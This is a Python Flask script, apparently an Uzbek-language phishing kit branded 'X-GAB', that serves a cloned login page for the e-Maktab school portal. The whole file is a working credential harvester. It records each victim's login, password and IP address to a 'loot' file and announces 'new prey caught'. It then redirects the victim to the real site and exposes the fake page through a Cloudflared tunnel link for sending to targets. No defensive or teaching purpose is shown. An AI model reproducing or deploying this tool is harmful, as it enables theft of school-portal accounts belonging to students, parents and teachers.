import os, time, subprocess, sys, re
from flask import Flask, render_template, request, redirect, send_from_directory
from colorama import Fore, Style, init

init(autoreset=True)

# Sening papkang nomi
FILES_DIR = 'eMaktab_eMaktab_ga_kirish_files'
app = Flask(__name__, template_folder='.', static_folder='.', static_url_path='')

def banner():
    os.system('clear')
    print(f"{Fore.MAGENTA}{Style.BRIGHT}  ██╗  ██╗       ██████╗  █████╗ ██████╗ ")
    print(f"{Fore.MAGENTA}{Style.BRIGHT}  ╚██╗██╔╝      ██╔════╝ ██╔══██╗██╔══██╗")
    print(f"{Fore.MAGENTA}{Style.BRIGHT}   ╚███╔╝ █████╗██║  ███╗███████║██████╔╝")
    print(f"{Fore.MAGENTA}{Style.BRIGHT}   ██╔██╗ ╚════╝██║   ██║██╔══██║██╔══██╗")
    print(f"{Fore.MAGENTA}{Style.BRIGHT}  ██╔╝ ██╗      ╚██████╔╝██║  ██║██████╔╝")
    print(f"{Fore.MAGENTA}{Style.BRIGHT}  ╚═╝  ╚═╝       ╚═════╝ ╚═╝  ╚═╝╚═════╝ ")
    print(f"{Fore.CYAN}{'='*55}")
    print(f"{Fore.GREEN}  [+] Muallif: {Fore.YELLOW}X-GAB")
    print(f"{Fore.GREEN}  [+] Tizim:   {Fore.YELLOW}Linux | Port: 8080")
    print(f"{Fore.CYAN}{'='*55}\n")

@app.route('/')
def index():
    return render_template('login.html')

# CSS/JS/Rasmlarni hamma papkalardan qidirib topish (404 xatolarini yo'qotadi)
@app.route('/<path:path>')
def send_assets(path):
    if os.path.exists(path):
        return send_from_directory('.', path)
    if os.path.exists(os.path.join(FILES_DIR, path)):
        return send_from_directory(FILES_DIR, path)
    return "Fayl topilmadi", 404

@app.route('/login', methods=['POST'])
def login():
    data = request.form
    user = data.get('Login') or data.get('login') or "Noma'lum"
    pw = data.get('Password') or data.get('password') or "Noma'lum"
    ip = request.remote_addr # IP manzilni ham olamiz

    with open("x-gab_oljalari.txt", "a") as f:
        f.write(f"VAQT: {time.ctime()} | IP: {ip} | LOGIN: {user} | PASS: {pw}\n")

    print(f"\n{Fore.RED}[!] X-GAB: YANGI O'LJA TUTILDI!")
    print(f"{Fore.GREEN}[+] IP:    {Fore.WHITE}{ip}")
    print(f"{Fore.GREEN}[+] LOGIN: {Fore.WHITE}{user}")
    print(f"{Fore.GREEN}[+] PAROL: {Fore.WHITE}{pw}")
    print(f"{Fore.CYAN}{'-'*45}")
    return redirect("https://emaktab.uz")

def get_cloudflared_link():
    print(f"{Fore.YELLOW}[*] Cloudflared tunnel ishga tushmoqda...")
    # Cloudflaredni fon rejimida yoqish
    proc = subprocess.Popen(['cloudflared', 'tunnel', '--url', 'http://127.0.0.1:8080'],
                            stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)

    # Linkni loglar ichidan qidirib topish
    for line in iter(proc.stdout.readline, ""):
        if "trycloudflare.com" in line:
            link = re.search(r'https://[a-zA-Z0-9-]+\.trycloudflare\.com', line)
            if link:
                return link.group(0)
    return None

def start():
    banner()
    print(f"{Fore.WHITE}  [1] e-Maktab ")
    print(f"{Fore.WHITE}  [0] Chiqish\n")

    cmd = input(f"{Fore.MAGENTA}X-GAB > {Fore.WHITE}")

    if cmd == '1':
        cf_link = get_cloudflared_link()
        if cf_link:
            print(f"\n{Fore.GREEN}[+] TAYYOR! Linkni foydalanuvchiga yuboring:")
            print(f"{Fore.CYAN}{Style.BRIGHT} {cf_link}")
            print(f"{Fore.CYAN}{'='*55}\n")
        else:
            print(f"{Fore.RED}[!] Cloudflared xatosi! Link olinmadi.")

        # Serverni terminal loglarisiz yoqamiz (chiroyli ko'rinishi uchun)
        import logging
        log = logging.getLogger('werkzeug')
        log.setLevel(logging.ERROR)
        app.run(port=8080, host='0.0.0.0')
    else:
        sys.exit()

if __name__ == "__main__":
    try:
        start()
    except KeyboardInterrupt:
        print(f"{Fore.RED}\n\n[!] To'xtatildi.")
        sys.exit()
